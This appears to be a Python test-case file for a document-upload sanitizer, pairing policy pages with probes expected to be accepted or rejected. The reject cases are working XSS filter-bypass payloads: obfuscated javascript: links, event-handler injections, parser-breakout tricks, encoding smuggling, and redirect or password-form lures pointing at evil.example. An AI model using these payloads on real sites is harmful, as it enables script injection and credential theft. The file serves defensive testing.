"""Upload probe cases from the security re-checks: (key, file name, content, expected verdict, group)."""

P = "<html><body><h1>TLS standard</h1><p>All endpoints must use TLS 1.2 or higher and managed identities.</p>{}</body></html>"
MD = "# TLS standard\n\nAll endpoints must use TLS 1.2 or higher and managed identities.\n\n{}\n"
SVG64 = "PHN2ZyB4bWxucz0naHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmcnIG9ubG9hZD0nYWxlcnQoMSknLz4="
ICON = "data:image/svg+xml;base64,PHN2ZyB4bWxucz0naHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmcnIHdpZHRoPScxNicgaGVpZ2h0PScxNic+PGNpcmNsZSBjeD0nOCcgY3k9JzgnIHI9JzYnLz48L3N2Zz4="
PNG = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="
WORD = '<html xmlns:o="urn:schemas-microsoft-com:office:office"><head><meta http-equiv=Content-Type content="text/html; charset=utf-8"><link rel=File-List href="std_files/filelist.xml"><!--[if gte mso 9]><xml><o:DocumentProperties><o:Author>EA</o:Author></o:DocumentProperties></xml><![endif]--><style>p.MsoNormal{margin:0}</style></head><body lang=EN-GB><p class=MsoNormal><![if !supportLists]>1.<![endif]>All endpoints must use TLS 1.2 or higher.<o:p></o:p></p></body></html>'
U = lambda s: ("U16", s)
# (key, filename, content, expect, group)
CASES = [
    ("H0_clean_html", "c.html", P.format(""), "accept", "control"),
    ("M0_clean_md", "c.md", MD.format(""), "accept", "control"),
    # v14 bypasses + SVG animate/set
    ("B1_quoted_gt_hides_href", "b1.html", P.format('<a title=">" href="javascript:alert(1)">details</a>'), "reject", "v14 bypass"),
    ("B2_quoted_gt_hides_onerror", "b2.html", P.format('<img title=">" src="x" onerror="alert(1)">'), "reject", "v14 bypass"),
    ("B5_meta_refresh_entity", "b5.html", P.format('<meta http-equiv="&#x72;efresh" content="0;url=https://evil.example">'), "reject", "v14 bypass"),
    ("B6_md_fake_fence_in_html_block", "b6.md", "# TLS standard\n\n<div>\n~~~\n<img src=x onerror=alert(1)>\n~~~\n</div>\n", "reject", "v14 bypass"),
    ("B7_md_backticks_in_attr", "b7.md", MD.format('<img src="`" onerror="alert(1)" title="`">'), "reject", "v14 bypass"),
    (
        "B3_svg_animate_values",
        "b3.html",
        P.format('<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text x="20" y="20">click me</text></a></svg>'),
        "reject",
        "v14 svg",
    ),
    (
        "B4_svg_set_to",
        "b4.html",
        P.format('<svg><a><set attributeName="href" to="javascript:alert(1)"/><text x="20" y="20">click me</text></a></svg>'),
        "reject",
        "v14 svg",
    ),
    # v14 false positives
    (
        "FP6_md_indented_code",
        "fp6.md",
        '# CSRF\n\nExample of a compliant form:\n\n    <form method="post" action="/transfer">\n      <input type="hidden" name="csrf" value="...">\n    </form>\n\nEvery state-changing form must carry a token.\n',
        "accept",
        "v14 FP",
    ),
    ("FP7_md_backslash_escaped", "fp7.md", "# Web security\n\nNever use inline \\<script> blocks; use CSP nonces instead.\n", "accept", "v14 FP"),
    ("FP8_html_svg_icon_img", "fp8.html", P.format(f'<p><img src="{ICON}" alt="status icon"> Compliant</p>'), "accept", "v14 FP"),
    # 16-form set
    ("H10_script_tag", "t.html", P.format("<script>alert(document.domain)</script>"), "reject", "16-form"),
    ("H7_uppercase_HTM_script", "s.HTM", P.format("<SCRIPT>alert(1)</SCRIPT>"), "reject", "16-form"),
    ("H1_entity_js_link", "a.html", P.format('<a href="&#106;avascript:alert(document.domain)">details</a>'), "reject", "16-form"),
    ("H2_tab_entity_js_link", "b.html", P.format('<a href="java&#x09;script:alert(1)">details</a>'), "reject", "16-form"),
    ("H9_svg_onload_in_html", "o.html", P.format("<svg/onload=alert(1)>"), "reject", "16-form"),
    ("H3_data_uri_link", "d.html", P.format('<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">details</a>'), "reject", "16-form"),
    ("H4_meta_refresh", "m.html", P.format('<meta http-equiv="refresh" content="0;url=https://evil.example">'), "reject", "16-form"),
    (
        "H5_base_and_form",
        "f.html",
        P.format('<base href="https://evil.example/"><form action="https://evil.example/login"><input type="password" name="p"></form>'),
        "reject",
        "16-form",
    ),
    ("H6_frame_applet", "g.html", P.format('<frameset><frame src="https://evil.example"></frameset><applet code="X.class"></applet>'), "reject", "16-form"),
    ("H8_markdown_raw_script", "s.md", MD.format("<script>alert(1)</script>"), "reject", "16-form"),
    ("M1_md_js_link", "l.md", MD.format("[details](javascript:alert(1))"), "reject", "16-form"),
    ("M2_md_iframe", "i.md", MD.format('<iframe src="https://evil.example"></iframe>'), "reject", "16-form"),
    ("M3_md_details_ontoggle", "dt.md", MD.format("<details open ontoggle=alert(1)>x</details>"), "reject", "16-form"),
    ("M4_md_meta_refresh_reversed", "mr.md", MD.format('<meta content="0;url=https://evil.example" http-equiv="Refresh">'), "reject", "16-form"),
    ("N1_dotmarkdown_raw_script", "s.markdown", MD.format("<script>alert(1)</script>"), "reject", "16-form"),
    ("N2_utf16_bom_html_script", "u.html", U("LEBOM"), "reject", "16-form"),
    # 8 earlier fixes (v12 items)
    (
        "FP1_md_javascript_language",
        "fp1.md",
        "# Approved languages\n\n- Java: 17 or later\n- JavaScript: ES2022 or later, TypeScript preferred\n- Python: 3.11 or later\n",
        "accept",
        "earlier fix",
    ),
    (
        "FP2_md_inline_code",
        "fp2.md",
        "# Web application security\n\n- Every `<form>` that changes state must carry a CSRF token.\n- Never use inline `<script>` blocks; use CSP nonces instead.\n",
        "accept",
        "earlier fix",
    ),
    (
        "FP3_html_escaped_code",
        "fp3.html",
        P.format("<p>Every &lt;form&gt; that changes state must carry a CSRF token. Never use inline &lt;script&gt; blocks.</p>"),
        "accept",
        "earlier fix",
    ),
    ("FP4_html_javascript_prose", "fp4.html", P.format("<p>JavaScript: ES2022 or later; TypeScript preferred.</p>"), "accept", "earlier fix"),
    (
        "FP5_md_fenced_code",
        "fp5.md",
        '# CSRF\n\nExample:\n\n```html\n<form method="post" action="/transfer">\n  <input type="hidden" name="csrf" value="...">\n</form>\n```\n',
        "accept",
        "earlier fix",
    ),
    ("N2b_utf16be_bom_html_script", "ub.html", U("BEBOM"), "reject", "earlier fix"),
    ("N2c_utf16_nobom_html_script", "un.html", U("LENOBOM"), "reject", "earlier fix"),
    ("N3_data_svg_link", "sv.html", P.format(f'<a href="data:image/svg+xml;base64,{SVG64}">diagram</a>'), "reject", "earlier fix"),
    # new parser: bypass probes
    ("C1_svg_style_breakout", "c1.html", P.format("<svg><style><img src=x onerror=alert(1)></style></svg>"), "reject", "new bypass"),
    ("C2_math_style_breakout", "c2.html", P.format("<math><style><img src=x onerror=alert(1)></style></math>"), "reject", "new bypass"),
    ("C3_noscript_attr_close", "c3.html", P.format('<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>'), "reject", "new bypass"),
    ("C4_noembed_attr_close", "c4.html", P.format('<noembed><p title="</noembed><img src=x onerror=alert(1)>"></noembed>'), "reject", "new bypass"),
    ("C5_noframes_attr_close", "c5.html", P.format('<noframes><p title="</noframes><img src=x onerror=alert(1)>"></noframes>'), "reject", "new bypass"),
    ("C6_xmp_attr_close", "c6.html", P.format('<xmp><p title="</xmp><img src=x onerror=alert(1)>"></xmp>'), "reject", "new bypass"),
    ("C7_textarea_attr_close", "c7.html", P.format('<textarea><p title="</textarea><img src=x onerror=alert(1)>"></textarea>'), "reject", "new bypass"),
    ("C8_title_attr_close", "c8.html", P.format('<title><p title="</title><img src=x onerror=alert(1)>"></title>'), "reject", "new bypass"),
    ("C9_abrupt_comment", "c9.html", P.format("<!--><img src=x onerror=alert(1)>-->"), "reject", "new bypass"),
    ("C10_abrupt_comment_dash", "c10.html", P.format("<!---><img src=x onerror=alert(1)>-->"), "reject", "new bypass"),
    ("C11_comment_bang_close", "c11.html", P.format("<!-- note --!><img src=x onerror=alert(1)> -->"), "reject", "new bypass"),
    ("C12_cdata_in_html", "c12.html", P.format("<![CDATA[><img src=x onerror=alert(1)>]]>"), "reject", "new bypass"),
    ("C13_slash_before_attr", "c13.html", P.format("<img src=x /onerror=alert(1)>"), "reject", "new bypass"),
    (
        "C14_iso2022jp_escape",
        "c14.html",
        ("RAW", b'<html><head><meta charset="iso-2022-jp"></head><body><h1>TLS standard</h1><img src=x o\x1b(Bnerror=alert(1)></body></html>'),
        "reject",
        "new bypass",
    ),
    ("C15_dup_href_first_wins", "c15.html", P.format('<a href="javascript:alert(1)" href="https://example.com/">details</a>'), "reject", "new bypass"),
    (
        "C16_dup_meta_refresh",
        "c16.html",
        P.format('<meta http-equiv="refresh" http-equiv="content-language" content="0;url=https://evil.example">'),
        "reject",
        "new bypass",
    ),
    ("C17_colon_entity", "c17.html", P.format('<a href="javascript&colon;alert(1)">details</a>'), "reject", "new bypass"),
    (
        "C18_animate_second_value",
        "c18.html",
        P.format('<svg><a><animate attributeName="href" values="https://example.com;javascript:alert(1)"/><text x="20" y="20">click me</text></a></svg>'),
        "reject",
        "new bypass",
    ),
    ("C19_md_noscript_attr_close", "c19.md", MD.format('<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>'), "reject", "new bypass"),
    ("C20_md_svg_style", "c20.md", MD.format("<svg><style><img src=x onerror=alert(1)></style></svg>"), "reject", "new bypass"),
    ("C21_md_abrupt_comment", "c21.md", MD.format("<!--><img src=x onerror=alert(1)>-->"), "reject", "new bypass"),
    ("C22_md_dup_href", "c22.md", MD.format('<a href="javascript:alert(1)" href="https://example.com/">details</a>'), "reject", "new bypass"),
    # new parser: false-positive probes
    ("F1_md_svg_data_image", "f1.md", MD.format(f"![status icon]({ICON})"), "accept", "new FP"),
    ("F2_html_word_export", "f2.html", WORD, "accept", "new FP"),
    ("F3_html_comment_with_script", "f3.html", P.format('<!-- legacy <script src="analytics.js"></script> removed in 2025 -->'), "accept", "new FP"),
    ("F4_html_png_srcset", "f4.html", P.format(f'<img srcset="{PNG} 1x, {PNG} 2x" alt="logo">'), "accept", "new FP"),
    (
        "F5_html_links",
        "f5.html",
        P.format('<a href="mailto:ea@example.com">EA</a> <a href="tel:+441234">call</a> <a href="#tls">TLS</a> <a href="../policies/tls.html">policy</a>'),
        "accept",
        "new FP",
    ),
    (
        "F6_html_textarea_code",
        "f6.html",
        P.format('<textarea readonly rows=4 cols=60><form method="post" action="/transfer"></form></textarea>'),
        "accept",
        "new FP",
    ),
    (
        "F7_html_title_markup",
        "f7.html",
        "<html><head><title>Forms: every <form> needs a CSRF token</title></head><body><p>See below.</p></body></html>",
        "accept",
        "new FP",
    ),
    (
        "F8_md_task_list_details",
        "f8.md",
        "# Checklist\n\n<details><summary>TLS</summary>\n\n- [x] TLS 1.2 or higher\n- [ ] HSTS\n\n</details>\n\nPress <kbd>Ctrl</kbd>+<kbd>C</kbd>.\n",
        "accept",
        "new FP",
    ),
    ("F9_md_png_link", "f9.md", MD.format(f"[download logo]({PNG})"), "accept", "new FP"),
    ("F10_html_svg_image_data", "f10.html", P.format(f'<svg width="16" height="16"><image href="{ICON}" width="16" height="16"/></svg>'), "accept", "new FP"),
    (
        "F11_html_source_svg",
        "f11.html",
        P.format(f'<picture><source srcset="{ICON}" type="image/svg+xml"><img src="{PNG}" alt="logo"></picture>'),
        "accept",
        "new FP",
    ),
    (
        "F12_md_prose_noscript_word",
        "f12.md",
        "# Accessibility\n\nPages must work without JavaScript; a `<noscript>` fallback is required.\n",
        "accept",
        "new FP",
    ),
]


def body(c):
    d = c[2]
    if isinstance(d, tuple):
        if d[0] == "RAW":
            return d[1]
        s = P.format("<script>alert(1)</script>")
        return {"LEBOM": ("\ufeff" + s).encode("utf-16-le"), "BEBOM": ("\ufeff" + s).encode("utf-16-be"), "LENOBOM": s.encode("utf-16-le")}[d[1]]
    return d.encode()


J = b"\x1b$B$3$s$K$A$O\x1b(B"
CASES += [
    (
        "S1_svg_set_onmouseover",
        "s1.html",
        P.format('<svg width="100" height="100"><rect id="r" width="100" height="100"><set attributeName="onmouseover" to="alert(1)"/></rect></svg>'),
        "reject",
        "v17 bypass",
    ),
    ("S2_math_xlink_href", "s2.html", P.format('<math><mi xlink:href="javascript:alert(1)">click</mi></math>'), "reject", "v17 bypass"),
    ("S3_md_entity_colon_link", "s3.md", MD.format("[details](javascript&#58;alert(1))"), "reject", "v17 bypass"),
    (
        "S4_iso2022jp_no_meta",
        "s4.html",
        ("RAW", b"<html><body><h1>TLS standard " + J + b"</h1><p>" + J + b"</p><img src=x o\x1b(Bnerror=alert(1)></body></html>"),
        "reject",
        "v17 bypass",
    ),
    (
        "S5_iso2022jp_meta_late",
        "s5.html",
        (
            "RAW",
            b"<html><head><title>TLS</title>"
            + b"<!-- "
            + b"x" * 1100
            + b' --><meta charset="iso-2022-jp"></head><body>'
            + J
            + b"<img src=x o\x1b(Bnerror=alert(1)></body></html>",
        ),
        "reject",
        "v17 bypass",
    ),
    ("S6_button_formaction", "s6.html", P.format('<button formaction="javascript:alert(1)">go</button>'), "reject", "v17 bypass"),
    ("S7_noscript_img_tracking", "s7.html", P.format('<noscript><img src="https://example.com/pixel.gif" alt=""></noscript>'), "accept", "v17 FP"),
    (
        "S8_link_icon_svg_data",
        "s8.html",
        f'<html><head><link rel="icon" type="image/svg+xml" href="{ICON}"><title>TLS</title></head><body><p>All endpoints must use TLS 1.2.</p></body></html>',
        "accept",
        "v17 FP",
    ),
    ("S9_video_poster_svg", "s9.html", P.format(f'<video controls poster="{ICON}" src="intro.mp4"></video>'), "accept", "v17 FP"),
    ("S10_md_svg_img_html", "s10.md", MD.format(f'<img src="{ICON}" alt="icon" width="16">'), "accept", "v17 FP"),
]
